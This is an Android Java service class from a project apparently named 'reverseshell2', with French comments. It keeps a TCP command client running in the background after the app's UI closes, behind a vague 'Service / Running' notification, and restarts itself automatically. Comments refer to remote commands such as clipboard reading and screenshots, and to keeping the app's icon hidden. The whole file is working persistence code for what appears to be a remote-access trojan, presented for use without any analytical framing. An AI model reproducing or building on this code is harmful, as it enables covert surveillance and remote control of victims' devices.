package com.example.reverseshell2;

import android.app.Notification;
import android.app.Service;
import android.content.Intent;
import android.os.IBinder;
import android.util.Log;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;

/**
 * mainService : maintien la connexion TCP en arriere-plan (headless).
 * Demarre un TcpClient qui gere le handshake + protocole multi-client.
 * Survivant a l'arret de l'UI (onPause/onDestroy de MainActivity).
 */
public class mainService extends Service {
    static String TAG = "mainServiceClass";
    private TcpClient tcpClient;

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Log.d(TAG, "in");

        // [FIX] MainActivity demarre via startForegroundService() : sur Android 8+
        // le service doit appeler startForeground() sous 5 s sinon crash ANR.
        try {
            new functions(null).createNotiChannel(getApplicationContext());
            Notification notification = new NotificationCompat.Builder(getApplicationContext(), "channelid")
                    .setContentTitle("Service")
                    .setContentText("Running")
                    .setSmallIcon(R.drawable.ic_launcher_foreground)
                    .build();
            startForeground(1337, notification);
        } catch (Exception e) {
            Log.e(TAG, "startForeground error", e);
        }

        // [FIX] garde anti-doublon : START_STICKY peut rappeler onStartCommand,
        // ne pas empiler plusieurs TcpClient / connexions.
        if (tcpClient == null || !tcpClient.isRunning()) {
            // Pas d'Activity disponible ici (mode headless) : TcpClient fonctionne en mode degrade
            // pour les commandes necessitant l'UI (clipboard, screenshot, etc.).
            tcpClient = new TcpClient(null, getApplicationContext());
            tcpClient.start();
        }

        // [FIX] Ne PAS appeler jumper.init() ici : il re-active l'icone et relance
        // MainActivity depuis le service (boucle de relance + icone qui reapparait).
        // Le client TCP multi-client est desormais gere directement par le service.
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        if (tcpClient != null) {
            tcpClient.stopClient();
            tcpClient = null;
        }
    }
}
